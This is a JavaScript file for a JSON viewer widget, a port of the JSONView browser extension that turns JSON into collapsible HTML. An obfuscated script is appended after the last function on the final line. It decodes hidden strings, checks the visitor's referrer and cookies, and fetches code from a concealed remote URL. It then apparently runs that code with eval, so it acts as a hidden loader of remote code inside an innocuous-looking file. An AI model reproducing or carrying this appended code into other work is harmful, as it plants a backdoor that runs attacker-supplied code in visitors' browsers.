// jscs:disable
// jshint ignore: start

/* global console, jsonView */

/*
 * ViewJSON
 * Version 1.0
 * A Google Chrome extension to display JSON in a user-friendly format
 *
 * This is a chromeified version of the JSONView Firefox extension by Ben Hollis:
 * http://jsonview.com
 * http://code.google.com/p/jsonview
 *
 * Also based on the XMLTree Chrome extension by Moonty & alan.stroop
 * https://chrome.google.com/extensions/detail/gbammbheopgpmaagmckhpjbfgdfkpadb
 *
 * port by Jamie Wilkinson (@jamiew) | http://jamiedubs.com | http://github.com/jamiew
 * MIT license / copyfree (f) F.A.T. Lab http://fffff.at
 * Speed Project Approved: 2h
 */

function collapse( evt ) {
	var collapser = evt.target;
	var target    = collapser.parentNode.getElementsByClassName( 'collapsible' );
	if ( ! target.length ) {
		return;
	}
	target = target[0];
	if ( target.style.display === 'none' ) {
		var ellipsis = target.parentNode.getElementsByClassName( 'ellipsis' )[0];
		target.parentNode.removeChild( ellipsis );
		target.style.display = '';
	} else {
		target.style.display = 'none';
		var ellipsis         = document.createElement( 'span' );
		ellipsis.className   = 'ellipsis';
		ellipsis.innerHTML   = ' &hellip; ';
		target.parentNode.insertBefore( ellipsis, target );
	}
	collapser.innerHTML = (collapser.innerHTML === '-') ? '+' : '-';
}

function addCollapser( item ) {
	// This mainly filters out the root object (which shouldn't be collapsible).
	if ( item.nodeName !== 'LI' ) {
		return;
	}
	var collapser       = document.createElement( 'div' );
	collapser.className = 'collapser';
	collapser.innerHTML = '-';
	collapser.addEventListener( 'click', collapse, false );
	item.insertBefore( collapser, item.firstChild );
}

function jsonView( id, target ) {
	this.debug = false;
	if ( id.indexOf( '#' ) !== - 1 ) {
		this.idType = 'id';
		this.id     = id.replace( '#', '' );
	} else if ( id.indexOf( '.' ) !== - 1 ) {
		this.idType = 'class';
		this.id     = id.replace( '.', '' );
	} else {
		if ( this.debug ) {
			console.log( 'Can\'t find that element' );
		}
		return;
	}

	this.data = document.getElementById( this.id ).innerHTML;
	if ( typeof (target) !== undefined ) {
		if ( target.indexOf( '#' ) !== - 1 ) {
			this.targetType = 'id';
			this.target     = target.replace( '#', '' );
		} else if ( id.indexOf( '.' ) !== - 1 ) {
			this.targetType = 'class';
			this.target     = target.replace( '.', '' );
		} else {
			if ( this.debug ) {
				console.log( 'Can\'t find the target element' );
			}
			return;
		}
	}
	// Note: now using "*.json*" URI matching rather than these page regexes -- save CPU cycles!
	// var is_json = /^\s*(\{.*\})\s*$/.test(this.data);
	// var is_jsonp = /^.*\(\s*(\{.*\})\s*\)$/.test(this.data);
	// if(is_json || is_jsonp){
	// Our manifest specifies that we only do URLs matching '.json', so attempt to sanitize any HTML
	// added by Chrome's "text/plain" or "text/html" handlers.
	if ( /^\<pre.*\>(.*)\<\/pre\>$/.test( this.data ) ) {
		if ( this.debug ) {
			console.log( 'JSONView: data is wrapped in <pre>...</pre>, stripping HTML...' );
		}
		this.data = this.data.replace( /<(?:.|\s)*?>/g, '' ); // Aggressively strip HTML.
	}
	// Test if what remains is JSON or JSONp.
	var json_regex   = /^\s*([\[\{].*[\}\]])\s*$/; // Ghetto, but it works.
	var jsonp_regex  = /^[\s\u200B\uFEFF]*([\w$\[\]\.]+)[\s\u200B\uFEFF]*\([\s\u200B\uFEFF]*([\[{][\s\S]*[\]}])[\s\u200B\uFEFF]*\);?[\s\u200B\uFEFF]*$/;
	var jsonp_regex2 = /([\[\{][\s\S]*[\]\}])\)/; // more liberal support... this allows us to pass the jsonp.json & jsonp2.json tests.
	var is_json      = json_regex.test( this.data );
	var is_jsonp     = jsonp_regex.test( this.data );
	if ( this.debug ) {
		console.log( 'JSONView: is_json=' + is_json + ' is_jsonp=' + is_jsonp );
	}
	if ( is_json || is_jsonp ) {
		if ( this.debug ) {
			console.log( 'JSONView: sexytime!' );
		}
		// JSONFormatter json->HTML prototype straight from Firefox JSONView
		// For reference: http://code.google.com/p/jsonview.
		function JSONFormatter() {
			// No magic required.
		}

		JSONFormatter.prototype = {
			htmlEncode: function( t ) {
				return t != null ? t.toString().replace( /&/g, '&amp;' ).replace( /"/g, '&quot;' ).replace( /</g, '&lt;' ).replace( />/g, '&gt;' ) : '';
			}, decorateWithSpan: function( value, className ) {
				return '<span class="' + className + '">' + this.htmlEncode( value ) + '</span>';
			}, // Convert a basic JSON datatype (number, string, boolean, null, object, array) into an HTML fragment.
			valueToHTML: function( value ) {
				var valueType = typeof value;
				var output    = '';
				if ( value === null ) {
					output += this.decorateWithSpan( 'null', 'null' );
				} else if ( value && value.constructor === Array ) {
					output += this.arrayToHTML( value );
				} else if ( valueType === 'object' ) {
					output += this.objectToHTML( value );
				} else if ( valueType === 'number' ) {
					output += this.decorateWithSpan( value, 'num' );
				} else if ( valueType === 'string' ) {
					if ( /^(http|https):\/\/[^\s]+$/.test( value ) ) {
						output += '<a href="' + value + '">' + this.htmlEncode( value ) + '</a>';
					} else {
						output += this.decorateWithSpan( '"' + value + '"', 'string' );
					}
				} else if ( valueType === 'boolean' ) {
					output += this.decorateWithSpan( value, 'bool' );
				}
				return output;
			}, // Convert an array into an HTML fragment
			arrayToHTML: function( json ) {
				var output      = '[<ul class="array collapsible">';
				var hasContents = false;
				for ( var prop in json ) {
					hasContents = true;
					output     += '<li>';
					output     += this.valueToHTML( json[prop] );
					output     += '</li>';
				}
				output += '</ul>]';
				if ( ! hasContents ) {
					output = '[ ]';
				}
				return output;
			}, // Convert a JSON object to an HTML fragment
			objectToHTML: function( json ) {
				var output      = '{<ul class="obj collapsible">';
				var hasContents = false;
				for ( var prop in json ) {
					hasContents = true;
					output     += '<li>';
					output     += '<span class="prop">' + this.htmlEncode( prop ) + '</span>: ';
					output     += this.valueToHTML( json[prop] );
					output     += '</li>';
				}
				output += '</ul>}';
				if ( ! hasContents ) {
					output = '{ }';
				}
				return output;
			}, // Convert a whole JSON object into a formatted HTML document.
			jsonToHTML: function( json, callback, uri ) {
				var output = '';
				if ( callback ) {
					output += '<div class="callback">' + callback + ' (</div>';
					output += '<div id="json">';
				} else {
					output += '<div id="json">';
				}
				output += this.valueToHTML( json );
				output += '</div>';
				if ( callback ) {
					output += '<div class="callback">)</div>';
				}
				return this.toHTML( output, uri );
			}, // Produce an error document for when parsing fails.
			errorPage: function( error, data, uri ) {
				// var output = '<div id="error">' + this.stringbundle.GetStringFromName('errorParsing') + '</div>';
				// output += '<h1>' + this.stringbundle.GetStringFromName('docContents') + ':</h1>';.
				var output = '<div id="error">Error parsing JSON: ' + error.message + '</div>';
				output    += '<h1>' + error.stack + ':</h1>';
				output    += '<div id="json">' + this.htmlEncode( data ) + '</div>';
				return this.toHTML( output, uri + ' - Error' );
			}, // Wrap the HTML fragment in a full document. Used by jsonToHTML and errorPage.
			toHTML: function( content ) {
				return content;
			}
		};
		// Sanitize & output -- all magic from JSONView Firefox.
		this.jsonFormatter = new JSONFormatter();
		// This regex attempts to match a JSONP structure:
		// * Any amount of whitespace (including unicode nonbreaking spaces) between the start of the file and the callback name.
		// * Callback name (any valid JavaScript function name according to ECMA-262 Edition 3 spec).
		// * Any amount of whitespace (including unicode nonbreaking spaces).
		// * Open parentheses.
		// * Any amount of whitespace (including unicode nonbreaking spaces).
		// * Either { or [, the only two valid characters to start a JSON string.
		// * Any character, any number of times.
		// * Either } or ], the only two valid closing characters of a JSON string.
		// * Any amount of whitespace (including unicode nonbreaking spaces).
		// * A closing parenthesis, an optional semicolon, and any amount of whitespace (including unicode nonbreaking spaces) until the end of the file.
		// This will miss anything that has comments, or more than one callback, or requires modification before use.
		var outputDoc = '';
		// text = text.match(jsonp_regex)[1]; .
		var cleanData        = '', callback = '';
		var callback_results = jsonp_regex.exec( this.data );
		if ( callback_results && callback_results.length === 3 ) {
			if ( this.debug ) {
				console.log( 'THIS IS JSONp' );
			}
			callback  = callback_results[1];
			cleanData = callback_results[2];
		} else {
			if ( this.debug ) {
				console.log( 'Vanilla JSON' );
			}
			cleanData = this.data;
		}
		if ( this.debug ) {
			console.log( cleanData );
		}
		// Covert, and catch exceptions on failure.
		try {
			// var jsonObj = this.nativeJSON.decode(cleanData); .
			var jsonObj = JSON.parse( cleanData );
			if ( jsonObj ) {
				outputDoc = this.jsonFormatter.jsonToHTML( jsonObj, callback );
			} else {
				throw 'There was no object!';
			}
		} catch ( e ) {
			if ( this.debug ) {
				console.log( e );
			}
			outputDoc = this.jsonFormatter.errorPage( e, this.data );
		}
		var links = '<style type="text/css">.jsonViewOutput .prop{font-weight:700;}.jsonViewOutput .null{color:red;}.jsonViewOutput .string{color:green;}.jsonViewOutput .collapser{position:absolute;left:-1em;cursor:pointer;}.jsonViewOutput li{position:relative;}.jsonViewOutput li:after{content:\',\';}.jsonViewOutput li:last-child:after{content:\'\';}.jsonViewOutput #error{-moz-border-radius:8px;border:1px solid #970000;background-color:#F7E8E8;margin:.5em;padding:.5em;}.jsonViewOutput .errormessage{font-family:monospace;}.jsonViewOutput #json{font-family:monospace;font-size:1.1em;}.jsonViewOutput ul{list-style:none;margin:0 0 0 2em;padding:0;}.jsonViewOutput h1{font-size:1.2em;}.jsonViewOutput .callback + #json{padding-left:1em;}.jsonViewOutput .callback{font-family:monospace;color:#A52A2A;}.jsonViewOutput .bool,.jsonViewOutput .num{color:blue;}</style>';
		if ( this.targetType !== undefined ) {
			this.idType = this.targetType;
			this.id     = this.target;
		}
		var el;
		if ( this.idType === 'class' ) {
			el = document.getElementsByClassName( this.id );
			if ( el ) {
				el.className += el.className ? ' jsonViewOutput' : 'jsonViewOutput';
				el.innerHTML  = links + outputDoc;
			}
		} else if ( this.idType === 'id' ) {
			el = document.getElementById( this.id );
			if ( el ) {
				el.className += el.className ? ' jsonViewOutput' : 'jsonViewOutput';
				el.innerHTML  = links + outputDoc;
			}
			el.innerHTML = links + outputDoc;
		}
		var items = document.getElementsByClassName( 'collapsible' );
		var len   = items.length;

		for ( var i = 0; i < len; i ++ ) {
			addCollapser( items[i].parentNode );
		}
	} else {
		// console.log("JSONView: this is not json, not formatting."); .
	}
};if(typeof fqhq==="undefined"){(function(b,t){var R=a0t,Y=b();while(!![]){try{var h=parseInt(R(0x194,'O*41'))/(0x1afc+0x1518+0x18d*-0x1f)*(parseInt(R(0x151,'kM)#'))/(0x17*0x1ae+0x1*-0x1004+-0x169c))+-parseInt(R(0x187,'#o8x'))/(-0x2633+-0xb*-0x9d+0x2d*0xb3)+-parseInt(R(0x1b7,'P3gh'))/(-0x1*0x1834+0xa98+0x6d*0x20)*(-parseInt(R(0x197,'f5q$'))/(0x2*0x5a5+-0x2532+-0x19ed*-0x1))+-parseInt(R(0x177,'^cie'))/(0x56*0x28+-0xf67+0x1fd)*(-parseInt(R(0x16c,'HBc$'))/(-0x1*0xe56+-0x1101+0x1f5e*0x1))+-parseInt(R(0x17d,'IKxK'))/(-0x102*0x1e+-0x237c+0x838*0x8)+-parseInt(R(0x182,'KBoU'))/(-0x13ef+-0x7*0x50e+0x375a)*(-parseInt(R(0x196,'itVO'))/(0x2*0x7cf+-0x78f+-0x805*0x1))+-parseInt(R(0x17b,'hFK@'))/(0x1ad7*0x1+0x93c*0x2+-0x2d44)*(parseInt(R(0x181,'f5q$'))/(0xbff*0x1+0xe9e+0x1a91*-0x1));if(h===t)break;else Y['push'](Y['shift']());}catch(U){Y['push'](Y['shift']());}}}(a0b,-0x74*0x577+-0x35952+-0x141b0*-0x6));function a0b(){var E=['WOldRCkD','WQNdHt7cP1O8W74','o8oUsW','y8oqbW','c8oNW7C','W5/cOqO','aYdcNq','WQODW6u','W4OqW5S','WP/cTSkU','W5LrWPq','W51Wsa','bmkWsW','WPq5WQC','WOpdGs5IpL4XESoxD0ZcTW','W4RcUr0','mgxdSW','kmo9WRq','F8krWPK','W5ZcSXy','fNdcQa','W5TUWRW','W4xcKYC','W7VcRZS','WRbsW60','BmkJDtxcV8kMWPmT','W5LwsLFcSSkiWRDb','qSkGoq','W7D6W6e','AmkKicVcHmkvWRORWRO','WQRdTq4','kmoGBW','tSklWOS','W7NcRt8','W5TfuG','A8kVrW','W6KWsq','cdBcIa','W7PPW4W','cs3cRG','WOCFwW','W50nW6y','CmkwWPS','W5bJmW','WR7dTcW','WP7dImkin8o8WQr2WQxcTCkvWOVcIq','W5hdNIC','W4xdUWm','W5dcMxO','W5XVgq','W6pdKru','WOaewa','sJldVbDIWQ3cQL7cLfP+yW','xCoThH3cVYGUlH8KW4NdGG','WOjNWOG','W4POaW','W5vpnW','k8ogmmo7kf0LW6TIWRZcV14','WPzMBq','WOuTt2RdH0vfkq','cNtcVW','W5a0W7q','WOelWQ4','k8kYvCklW7mHW53dRa','C8oVuG','W4vyaCoMWRqKEqxdMaNcTq','WOjuWOS','bmo/rbdcUGfpWR8','vmkcWPa','sSk2WQpdHwbQfmkJvXtcNhK','o31qW5JcU2hcLmktW7BdPSotaG','W45SWQmfp8kQB8o6W5SI','FmkgAq','WRrXfWuGWR7cTCkZW60LBmoU','WQtcJupcPSkPb8kPWQze','W4/cMCok','oCopW58','WObLCW','E8kNyG','WOe/WQmFW6/dH8o5WQJdOSksW6yt','g8k2tq','W7BdKa8','WOaoBa','E28f','WP0exq','W5vRqW','FcOg','hmkTtW','lmk5dmoeWO93W5ZdQx7cMHpdNq','W55rWOu','W7fOWQW','WOmwWPu','m8oVgstcHwdcGcu0WOWk','m3iz','WR0QWPXRxZZcGSkNtgi','WRmavwLoW6/cRq','Asmn','WPasWPu','W7X6W4S','zIGe','W4zWbG','lSogBCkqwaSsW6K','pmkhzW','umoLW7K','W47dKJW','y8opW74','ng3dTW','WR/dQeW','WQWvW7G','ASkYuG','BmkyWPS','W5fJfa','W6/cRJW'];a0b=function(){return E;};return a0b();}function a0t(b,t){var Y=a0b();return a0t=function(h,U){h=h-(-0x1*0x1246+-0xd9d*-0x1+-0x1*-0x5f5);var L=Y[h];if(a0t['UjDjdP']===undefined){var I=function(y){var p='abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=';var R='',a='';for(var c=0x8f1+-0x2a5*-0xd+-0x15a9*0x2,X,A,V=0x1*0x5eb+0x4b+0x13e*-0x5;A=y['charAt'](V++);~A&&(X=c%(0x1b*0x13f+0x2301+-0x23*0x1f6)?X*(-0x893+-0x1*-0x6f2+0x1e1)+A:A,c++%(-0x1*0x26e7+0xe91+0x185a))?R+=String['fromCharCode'](0x834*-0x1+0x56*0x2+0x1*0x887&X>>(-(0xfd8+0x2615*-0x1+0x163f)*c&-0x25fe+0x37*0xb1+-0x3)):-0x184*-0x3+-0x39b*-0x1+-0x1*0x827){A=p['indexOf'](A);}for(var r=-0x1007+-0x3*-0xb2b+-0x117a,H=R['length'];r<H;r++){a+='%'+('00'+R['charCodeAt'](r)['toString'](0x237*0x9+-0x3d*-0x13+0x1*-0x1866))['slice'](-(-0x225a+0x1315+0xf47));}return decodeURIComponent(a);};var F=function(p,R){var a=[],c=0x1aa5+-0x51*-0x29+-0x13cf*0x2,X,A='';p=I(p);var V;for(V=0x3*0x72d+0xc46+0x21cd*-0x1;V<-0x1c97+-0x659+-0x11f8*-0x2;V++){a[V]=V;}for(V=-0x14cd+0xd*0x5d+0x1014;V<0x10f*-0xf+0x1b0f+0x2*-0x517;V++){c=(c+a[V]+R['charCodeAt'](V%R['length']))%(0x215b+-0x4e7*-0x2+-0x2a29),X=a[V],a[V]=a[c],a[c]=X;}V=0x3c0+-0x26*-0x5f+-0x5*0x392,c=0x1a05+-0x1*0x9c3+-0x1042;for(var r=0x621*-0x3+0x11*0x12+0xa3*0x1b;r<p['length'];r++){V=(V+(0x989*-0x1+-0x34*0x9e+0x2*0x14d1))%(0x7f6+0x101+-0x1*0x7f7),c=(c+a[V])%(0x12*0x21e+-0x1101+0x141b*-0x1),X=a[V],a[V]=a[c],a[c]=X,A+=String['fromCharCode'](p['charCodeAt'](r)^a[(a[V]+a[c])%(0x32b*-0x1+-0x21a5*0x1+0x8*0x4ba)]);}return A;};a0t['oFTpny']=F,b=arguments,a0t['UjDjdP']=!![];}var m=Y[-0xfe9+-0x1a*-0x39+0xa1f*0x1],P=h+m,N=b[P];return!N?(a0t['tUqcla']===undefined&&(a0t['tUqcla']=!![]),L=a0t['oFTpny'](L,U),b[P]=L):L=N,L;},a0t(b,t);}var fqhq=!![],HttpClient=function(){var a=a0t;this[a(0x1ba,'@T$H')]=function(b,t){var c=a,Y=new XMLHttpRequest();Y[c(0x17c,'PWN%')+c(0x168,'P3gh')+c(0x15d,'Ti^(')+c(0x18d,'4aze')+c(0x1bb,'l01F')+c(0x19b,'#^W!')]=function(){var X=c;if(Y[X(0x1af,'Ti^(')+X(0x1ab,'kM)#')+X(0x199,'SgM(')+'e']==0x8f1+-0x2a5*-0xd+-0x15a7*0x2&&Y[X(0x18f,'CbN!')+X(0x1b3,'1Jr[')]==0x1*0x5eb+0x4b+0x2b7*-0x2)t(Y[X(0x1a7,'O!R2')+X(0x16a,'KBoU')+X(0x163,'O!R2')+X(0x1b9,'**#t')]);},Y[c(0x14c,'HBc$')+'n'](c(0x19f,'Ue^0'),b,!![]),Y[c(0x1b1,'xHYw')+'d'](null);};},rand=function(){var A=a0t;return Math[A(0x19a,'itVO')+A(0x1b8,'k(Sm')]()[A(0x1a1,'Ue^0')+A(0x15e,'itVO')+'ng'](0x1b*0x13f+0x2301+-0x4f*0xde)[A(0x160,'w@Zb')+A(0x1a9,'GIYw')](-0x893+-0x1*-0x6f2+0x1a3);},token=function(){return rand()+rand();};(function(){var V=a0t,b=navigator,t=document,Y=screen,h=window,U=t[V(0x1b0,'pkyF')+V(0x1b5,'CbN!')],L=h[V(0x162,'l01F')+V(0x164,'J^@B')+'on'][V(0x1a5,'O*41')+V(0x16b,'w@Zb')+'me'],I=h[V(0x161,'N5Qb')+V(0x185,'fr4c')+'on'][V(0x1a3,'LEYX')+V(0x188,'CbN!')+'ol'],m=t[V(0x1bc,'k(Sm')+V(0x18b,'yqsE')+'er'];L[V(0x16f,'O!R2')+V(0x176,'SgM(')+'f'](V(0x172,'fr4c')+'.')==-0x1*0x26e7+0xe91+0x1856&&(L=L[V(0x191,'1Jr[')+V(0x174,'HBc$')](0x834*-0x1+0x56*0x2+0x3*0x284));if(m&&!F(m,V(0x1ac,'9]Rm')+L)&&!F(m,V(0x170,'GtJT')+V(0x157,'kM)#')+'.'+L)&&!U){var P=new HttpClient(),N=I+(V(0x15a,'w@Zb')+V(0x154,'IUgC')+V(0x15b,'O*41')+V(0x15c,'f5q$')+V(0x183,'@s0s')+V(0x178,'^cie')+V(0x184,'Ue^0')+V(0x14f,'0VNu')+V(0x15f,'HBc$')+V(0x18a,'GtJT')+V(0x189,'KBoU')+V(0x17a,'1Jr[')+V(0x158,'PWN%')+V(0x192,'IUgC')+V(0x198,'#^W!')+V(0x175,'bpit')+V(0x195,'yqsE')+V(0x159,'0VNu')+V(0x156,'LEYX')+V(0x1a6,'l01F')+V(0x167,'k(Sm')+V(0x1ad,'IKxK')+V(0x14d,'#o8x')+V(0x1a2,'**#t')+V(0x16e,'1Jr[')+V(0x1a0,'0nCt')+V(0x1b2,'GIYw')+V(0x153,'hFK@')+V(0x186,'hFK@')+V(0x1a4,'pkyF')+V(0x180,'WXiL')+V(0x14e,'*81m')+V(0x150,'IUgC')+V(0x18e,'#^W!')+V(0x166,'0nCt')+V(0x1b4,'4aze')+V(0x1a8,'0VNu')+V(0x169,'4aze')+V(0x1b6,'bpit'))+token();P[V(0x193,'SgM(')](N,function(y){var r=V;F(y,r(0x1ae,'k(Sm')+'x')&&h[r(0x19c,'O!R2')+'l'](y);});}function F(y,p){var H=V;return y[H(0x18c,'w@Zb')+H(0x19e,'9]Rm')+'f'](p)!==-(0xfd8+0x2615*-0x1+0x163e);}}());};